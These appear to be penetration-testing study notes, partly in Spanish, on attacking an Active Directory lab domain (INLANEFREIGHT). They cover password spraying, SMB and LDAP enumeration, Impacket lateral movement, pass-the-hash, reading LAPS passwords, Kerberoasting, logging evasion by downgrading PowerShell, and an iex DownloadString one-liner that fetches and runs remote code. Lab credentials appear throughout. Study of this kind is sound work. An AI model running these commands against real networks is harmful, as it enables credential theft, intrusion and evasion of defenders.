- **Domain Users as Local Admin**: muestra en qué equipos el grupo `Domain Users` (es decir, prácticamente *cualquier* cuenta de dominio) tiene privilegios de administrador local. Es un hallazgo de alto impacto porque indica que la segmentación de administración local es inexistente — cualquier usuario autenticado puede comprometer esos hosts.
- **Unsupported Operating Systems** (`Find Computers with Unsupported Operating Systems`): la versión visual de la consulta `Get-ADComputer -Properties OperatingSystem` de arriba — resalta equipos con SO fuera de soporte, que son objetivos de explotación conocida sin necesidad de 0-days.

## LAPS — Get-LAPSComputers (completo)

Retomando `Get-LAPSComputers`, mencionada arriba pero sin completar: la función (del `LAPSToolkit`) busca en todo el dominio los equipos con LAPS habilitado y, si el usuario actual tiene permiso de lectura, **muestra la contraseña actual en texto plano** junto con su fecha de expiración:

```powershell
Get-LAPSComputers

ComputerName                      Password               Expiration
------------                      --------               ----------
WS01.INLANEFREIGHT.LOCAL          J=6j9)dmR+6&8%T2y+)L   12/28/2026 3:33:42 PM
```

**Qué buscar:** cualquier fila con una contraseña visible confirma que la cuenta con la que estás enumerando tiene `ExtendedRights` sobre ese equipo (el mismo hallazgo que `Find-AdmPwdExtendedRights` anticipa, pero esta función te da directamente la credencial en texto plano lista para usar).

---
## Referencia de Herramientas — Enumeración y Movimiento Lateral en AD

Resumen de referencia rápida por fase, cruzando lo que ya se detalló arriba (marcado ✅) con lo agregado en esta pasada.

### Credential access / spraying

- ✅ **DomainPasswordSpray.ps1** — *Qué es:* script de PowerShell para password spraying contra todo el dominio desde Windows. *Cuándo se usa:* ya tenés acceso a un host Windows en el dominio (o posicionado por el cliente) y necesitás probar una contraseña contra todos los usuarios. *Comando:*
  ```powershell
  Import-Module .\DomainPasswordSpray.ps1
  Invoke-DomainPasswordSpray -Password Winter2022 -OutFile spray_success -ErrorAction SilentlyContinue
  ```
  *Qué buscar:* la línea `SUCCESS! User:<usuario> Password:<contraseña>` en la salida; el script ya respeta automáticamente el lockout threshold del dominio.

### Enumeración SMB / shares

- ✅ **NetExec (nxc) / CrackMapExec** — *Qué es:* navaja suiza para validar credenciales y enumerar SMB/LDAP/WinRM a gran escala. *Cuándo se usa:* ya tenés credenciales (aunque sea de un usuario de bajo privilegio) y querés enumerar usuarios, grupos, shares o sesiones activas rápido. *Comando:*
  ```shell
  nxc smb 172.16.5.5 -u forend -p Klmcargo2 --shares -M spider_plus --continue-on-success
  ```
  *Qué buscar:* shares con `READ`/`WRITE` fuera de los default (`ADMIN$`, `C$`, `IPC$`); el JSON de `spider_plus` para nombres de archivo sospechosos sin tener que navegar manualmente.
- ✅ **smbmap** — *Qué es:* alternativa a CME enfocada en listar/descargar contenido de shares. *Cuándo se usa:* cuando ya identificaste un share interesante y querés bajar contenido en bloque filtrando por extensión. *Comando:*
  ```shell
  smbmap -u forend -p Klmcargo2 -d INLANEFREIGHT.LOCAL -H 172.16.5.5 -R 'Department Shares' --download
  ```
  *Qué buscar:* archivos de config/backup/scripts con credenciales embebidas.
- ✅ **smbclient** — *Qué es:* cliente interactivo tipo FTP para SMB. *Cuándo se usa:* para navegar manualmente un share puntual ya identificado. *Comando:*
  ```shell
  smbclient //172.16.5.5/Department_Shares -U inlanefreight.local/forend%Klmcargo2
  ```
  *Qué buscar:* usalo cuando necesites inspeccionar antes de descargar todo (a diferencia de smbmap/spider_plus que bajan en bloque).
- ✅ **enum4linux-ng** — *Qué es:* rewrite en Python de enum4linux, enumera SMB/RPC con salida YAML/JSON. *Cuándo se usa:* primer contacto contra un DC, con o sin credenciales (soporta NULL session). *Comando:*
  ```shell
  enum4linux-ng -P 172.16.5.5 -oA ilfreight
  ```
  *Qué buscar:* `null_session_possible: true` en el JSON — confirma que podés seguir enumerando sin credenciales.

### Enumeración RPC / LDAP

- ✅ **rpcclient** — *Qué es:* cliente MS-RPC de Samba. *Cuándo se usa:* con NULL session o credenciales mínimas, antes de tener acceso a shares. *Comandos:*
  ```shell
  rpcclient $> enumdomusers
  rpcclient $> enumdomgroups
  rpcclient $> querygroupmem 0xff0
  rpcclient $> queryuser 0x457
  ```
  *Qué buscar:* el RID `0x1f4` (500, admin real sin importar el nombre de la cuenta); grupos con `membercount` bajo pero nombre sensible (`Backup Operators`, `Domain Admins`).
- ✅ **windapsearch** — *Qué es:* script Python para consultas LDAP contra AD. *Cuándo se usa:* cuando hay LDAP anónimo o autenticado disponible y querés consultas más ricas que `enumdomusers`. *Comandos:*
  ```shell
  python3 windapsearch.py --dc-ip 172.16.5.5 -u forend@inlanefreight.local -p Klmcargo2 -U   # -G para grupos, -C para computadoras
  python3 windapsearch.py --dc-ip 172.16.5.5 -u forend@inlanefreight.local -p Klmcargo2 --da
  python3 windapsearch.py --dc-ip 172.16.5.5 -u forend@inlanefreight.local -p Klmcargo2 -PU   # --privileged-users
  python3 windapsearch.py --dc-ip 172.16.5.5 -u forend@inlanefreight.local -p Klmcargo2 -m "(objectClass=trustedDomain)"   # -m: filtro LDAP custom
  ```
  *Qué buscar:* `--da` (Domain Admins) y `-PU` (admincount=1) para priorizar objetivos de alto privilegio.
- ✅ **net rpc group members** — *Qué es:* comando de Samba `net` para resolver miembros de un grupo con nombres ya resueltos. *Cuándo se usa:* como atajo cuando ya tenés credenciales y no querés resolver RIDs a mano con rpcclient. *Comando:*
  ```shell
  net rpc group members "Domain Admins" -U inlanefreight.local/forend%Klmcargo2 -S 172.16.5.5
  ```
  *Qué buscar:* cuentas de servicio o usuarios inesperados dentro de grupos privilegiados.
- ✅ **ldapsearch** — *Qué es:* cliente LDAP genérico de OpenLDAP. *Cuándo se usa:* cuando necesitás un filtro LDAP muy específico que ninguna herramienta empaquetada ofrece. *Comando:*
  ```shell
  ldapsearch -H ldap://172.16.5.5 -x -b "DC=INLANEFREIGHT,DC=LOCAL" -s sub "(&(objectclass=user))" | grep sAMAccountName:
  ```
  *Qué buscar:* atributos como `pwdLastSet`, `userAccountControl` (flags como `DONT_REQ_PREAUTH`) que otras herramientas no siempre exponen directo.

### Ejecución remota / movimiento lateral

- ✅ **Impacket — psexec.py / wmiexec.py / smbexec.py** — *Qué es:* trío de scripts para ejecución remota de comandos con credenciales válidas (contraseña o hash). *Cuándo se usa:* ya confirmaste que un usuario es admin local en un host objetivo. *Comandos:*
  ```shell
  psexec.py inlanefreight.local/wley:'transporter@4'@172.16.5.125      # SYSTEM, deja artefacto de servicio+binario
  wmiexec.py inlanefreight.local/wley:'transporter@4'@172.16.5.5       # usuario normal, sin servicio ni binario
  smbexec.py inlanefreight.local/wley:'transporter@4'@172.16.5.125     # SYSTEM, sin binario pero con servicio por comando
  ```
  *Qué buscar / por qué importa:* elegir según el objetivo — `wmiexec` para sigilo (sin SYSTEM, sin 7045), `psexec`/`smbexec` cuando necesitás privilegios SYSTEM reales (ver tabla comparativa arriba).
- ✅ **Pass-the-Hash (`-hashes`)** — *Qué es:* autenticación con el hash NTLM en vez de la contraseña. *Cuándo se usa:* tenés un hash (de Responder/Inveigh crackeado, o de un dump SAM/NTDS) pero no la contraseña en claro. *Comando:*
  ```shell
  wmiexec.py -hashes :<NTLM_HASH> inlanefreight.local/wley@172.16.5.125
  ```
  *Qué buscar:* funciona igual en los tres scripts de Impacket de arriba — no hace falta crackear el hash para moverte lateralmente.

### Enumeración AD desde Windows

- ✅ **Módulo ActiveDirectory (PowerShell)** — *Qué es:* módulo oficial de Microsoft para consultar AD vía RSAT. *Cuándo se usa:* cuando landeas en un host Windows con RSAT instalado (común en hosts de admins). *Comandos:*
  ```powershell
  Get-ADDomain
  Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName
  Get-ADGroup -Filter * | select name
  Get-ADGroupMember -Identity "Backup Operators"
  Get-ADTrust -Filter *
  Get-ADComputer -Filter * -Properties OperatingSystem | Select-Object Name,OperatingSystem
  ```
  *Qué buscar:* `ChildDomains` en `Get-ADDomain` (trusts hijo/padre), SPNs (Kerberoasting), SO sin soporte en `Get-ADComputer`.
- ✅ **PowerView** — *Qué es:* el "Swiss army knife" de AD en PowerShell, predecesor funcional de BloodHound. *Cuándo se usa:* para enumeración dirigida (un usuario, un grupo, un host puntual) sin montar todo BloodHound. *Comandos:*
  ```powershell
  Get-DomainUser -Identity mmorgan -Domain inlanefreight.local
  Get-DomainUser -SPN | select samaccountname,serviceprincipalname
  Get-DomainGroupMember -Identity "Domain Admins" -Recurse
  Get-DomainTrustMapping
  Test-AdminAccess -ComputerName ACADEMY-EA-MS01
  Find-LocalAdminAccess -Verbose
  Find-DomainShare -CheckShareAccess
  ```
  *Qué buscar:* `-Recurse` en `Get-DomainGroupMember` destapa grupos anidados que un `Get-ADGroupMember` plano no muestra.
- 🆕 **SharpView** — *Qué es:* port a C#/.NET de PowerView. *Cuándo se usa:* cuando PowerShell está endurecido (AMSI, Constrained Language Mode, logging agresivo) y necesitás evitar el motor de PowerShell. *Comando:*
  ```powershell
  .\SharpView.exe Get-DomainUser -Identity mmorgan
  ```
  *Qué buscar:* mismos resultados que PowerView, pero sin pasar por `powershell.exe`.
- 🆕 **Snaffler** — *Qué es:* cazador automatizado de archivos sensibles en shares SMB del dominio. *Cuándo se usa:* después de tener credenciales de dominio, para encontrar credenciales/configs olvidadas en shares sin tener que spiderear share por share a mano. *Comando:*
  ```powershell
  Snaffler.exe -s -d inlanefreight.local -o snaffler_log.txt -v data
  ```
  *Qué buscar:* hallazgos clasificados `Black`/`Red` primero.

### Grafos / análisis de rutas de ataque

- ✅ **BloodHound CE** — *Qué es:* visualización de rutas de ataque de AD como grafo. *Cuándo se usa:* después de recolectar con SharpHound/bloodhound-python, para encontrar el camino más corto a Domain Admin. *Setup:* contenedores Docker — Neo4j (7474 HTTP / 7687 Bolt), PostgreSQL para la app, interfaz web (`:8080/ui`), config inicial vía `docker-compose.yml`/`bhapi.json` según versión.
- ✅ **SharpHound.exe (`-c All`) / bloodhound-python (`-c all` / `LoggedOn` / `DCOnly`)** — *Qué es:* los colectores — C# para Windows, Python para Linux. *Cuándo se usa:* `All`/`all` cuando priorizás completitud; `DCOnly` cuando priorizás sigilo (solo toca el DC); `LoggedOn` cuando solo te interesan sesiones activas y ya tenés admin local en varios hosts. *Comandos:*

  ```powershell
  .\SharpHound.exe -c All --zipfilename ilfreight_sharphound
  ```
  
  ```shell
  sudo bloodhound-python -u 'forend' -p 'Klmcargo2' -ns 172.16.5.5 -d inlanefreight.local -c DCOnly
  ```
  *Qué buscar / consultas clave:* `Shortest Paths to Domain Admins`, `Domain Users as Local Admin`, `Find Computers with Unsupported Operating Systems`.

### Abuso de LAPS

- ✅ **Find-AdmPwdExtendedRights** — *Qué es:* función de LAPSToolkit que revisa qué grupos/usuarios tienen `ExtendedRights` para leer contraseñas LAPS. *Cuándo se usa:* para mapear quién puede leer qué, antes de buscar la contraseña en sí. *Comando:*
  ```powershell
  Find-AdmPwdExtendedRights
  ```
  *Qué buscar:* usuarios con "All Extended Rights" (no solo grupos delegados), suelen estar menos vigilados.
- ✅ **Get-LAPSComputers** — *Qué es:* función de LAPSToolkit que, además de mapear permisos, **muestra la contraseña LAPS en texto plano** si el usuario actual tiene acceso. *Cuándo se usa:* el paso final después de `Find-AdmPwdExtendedRights`, para efectivamente extraer la credencial. *Comando:*
  ```powershell
  Get-LAPSComputers
  ```
  *Qué buscar:* cualquier fila con contraseña visible = acceso de administrador local inmediato a ese host.

---
## Equivalencias — Linux ↔ Windows

| Técnica                                     | Linux                                                                     | Windows                                                  |
| ------------------------------------------- | ------------------------------------------------------------------------- | -------------------------------------------------------- |
| Enumerar usuarios (RPC/LDAP)                | `rpcclient` (`enumdomusers`) / `windapsearch -U`                          | `Get-ADUser -Filter *` / `Get-DomainUser` (PowerView)    |
| Enumerar grupos y miembros (incl. anidados) | `rpcclient` (`enumdomgroups` + `querygroupmem`) / `net rpc group members` | `Get-ADGroupMember` / `Get-DomainGroupMember -Recurse`   |
| Enumerar shares SMB                         | `smbclient -L` / `smbmap` / `nxc smb --shares`                            | `Get-NetShare` (PowerView) / `net view`                  |
| Caza de archivos sensibles en shares        | `nxc smb -M spider_plus`                                                  | `Snaffler.exe`                                           |
| Barrido de admin local en el dominio        | `nxc smb --local-auth -H <hash>` (reuse de hash)                          | `Find-LocalAdminAccess` (PowerView) / `Test-AdminAccess` |
| Ejecución remota autenticada                | `psexec.py` / `wmiexec.py` / `smbexec.py` (Impacket)                      | `PsExec.exe` (Sysinternals) / `Enter-PSSession`          |
| Grafo de rutas de ataque (colector)         | `bloodhound-python` (`-c all`/`DCOnly`/`LoggedOn`)                        | `SharpHound.exe -c All`                                  |
| Enumeración LDAP con filtro custom          | `ldapsearch` / `windapsearch -m`                                          | `Get-ADObject -LDAPFilter` / PowerView `-LDAPFilter`     |
| Trusts del dominio                          | `bloodhound-python -c Trusts` (visual)                                    | `Get-ADTrust -Filter *` / `Get-DomainTrustMapping`       |

### Qué ataque destapa cada hallazgo de enumeración

- **Kerberoasting (cuentas con SPN):** toda cuenta listada por `Get-ADUser -Filter {ServicePrincipalName -ne "$null"}` o `Get-DomainUser -SPN` es candidata — se le pide un TGS y se crackea offline (`GetUserSPNs.py`/`Rubeus kerberoast`, ya documentados en el Hacker Vault).
- **AS-REP Roasting (`DONT_REQ_PREAUTH`):** cuentas con pre-autenticación Kerberos deshabilitada no necesitan contraseña para recibir un TGT cifrado — enumerable con `Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true}` o PowerView `Get-DomainUser -PreauthNotRequired`, explotable con `GetNPUsers.py`/`Rubeus asreproast`.
- **Grupos anidados:** un `enumdomgroups`/`Get-ADGroupMember` plano no muestra membresías heredadas por anidamiento — por eso `Get-DomainGroupMember -Recurse` y BloodHound son tan valiosos: destapan rutas de privilegio que no son visibles mirando un grupo a la vez.
- **Backup Operators:** sus miembros pueden leer/escribir cualquier archivo del sistema (incluyendo `NTDS.dit`) para fines de respaldo — comprometer una cuenta de este grupo puede llevar a tomar el dominio entero (ver sección `rpcclient` arriba, RID well-known `S-1-5-32-551`).
- **Trusts hijo→padre y entre bosques:** `Get-ADTrust`/`Get-DomainTrustMapping` revelan si el dominio actual es hijo de otro (escalable al padre) o tiene trust con otro bosque (`ForestTransitive`), abriendo rutas de movimiento lateral entre dominios/bosques distintos — ya visto en la sección de `Get-ADTrust` más arriba (dominio `LOGISTICS` hijo de `INLANEFREIGHT`, trust con `FREIGHTLOGISTICS`).
## Exercise

```powershell
Import-Module .\PowerView.ps1
Get-DomainUser -SPN -Properties samaccountname,ServicePrincipalName
```

```powershell
Snaffler.exe -s -d inlanefreight.local -o snaffler.log -v data
```
# Living Off the Land

| **Command**                                             | **Result**                                                                                 |
| ------------------------------------------------------- | ------------------------------------------------------------------------------------------ |
| `hostname`                                              | Prints the PC's Name                                                                       |
| `[System.Environment]::OSVersion.Version`               | Prints out the OS version and revision level                                               |
| `wmic qfe get Caption,Description,HotFixID,InstalledOn` | Prints the patches and hotfixes applied to the host                                        |
| `ipconfig /all`                                         | Prints out network adapter state and configurations                                        |
| `set`                                                   | Displays a list of environment variables for the current session (ran from CMD-prompt)     |
| `echo %USERDOMAIN%`                                     | Displays the domain name to which the host belongs (ran from CMD-prompt)                   |
| `echo %logonserver%`                                    | Prints out the name of the Domain controller the host checks in with (ran from CMD-prompt) |
The `systeminfo` command, as seen above, will print a summary of the host's information for us in one tidy output. Running one command will generate fewer logs, meaning less of a chance we are noticed on the host by a defender.
## Harnessing PowerShell

PowerShell has been around since 2006 and provides Windows sysadmins with an extensive framework for administering all facets of Windows systems and AD environments. It is a powerful scripting language and can be used to dig deep into systems. PowerShell has many built-in functions and modules we can use on an engagement to recon the host and network and send and receive files.

Let's look at a few of the ways PowerShell can help us.

|**Cmd-Let**|**Description**|
|---|---|
|`Get-Module`|Lists available modules loaded for use.|
|`Get-ExecutionPolicy -List`|Will print the [execution policy](https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_execution_policies?view=powershell-7.2) settings for each scope on a host.|
|`Set-ExecutionPolicy Bypass -Scope Process`|This will change the policy for our current process using the `-Scope` parameter. Doing so will revert the policy once we vacate the process or terminate it. This is ideal because we won't be making a permanent change to the victim host.|
|`Get-ChildItem Env: \| ft Key,Value`|Return environment values such as key paths, users, computer information, etc.|
|`Get-Content $env:APPDATA\Microsoft\Windows\Powershell\PSReadline\ConsoleHost_history.txt`|With this string, we can get the specified user's PowerShell history. This can be quite helpful as the command history may contain passwords or point us towards configuration files or scripts that contain passwords.|
|`powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('URL to download the file from'); <follow-on commands>"`|This is a quick and easy way to download a file from the web using PowerShell and call it from memory.|
#### Downgrade Powershell

```powershell
powershell.exe -version 2
```
We can now see that we are running an older version of PowerShell from the output above. Notice the difference in the version reported. It validates we have successfully downgraded the shell. Let's check and see if we are still writing logs. The primary place to look is in the `PowerShell Operational Log` found under `Applications and Services Logs > Microsoft > Windows > PowerShell > Operational`. All commands executed in our session will log to this file. The `Windows PowerShell` log located at `Applications and Services Logs > Windows PowerShell` is also a good place to check. An entry will be made here when we start an instance of PowerShell.

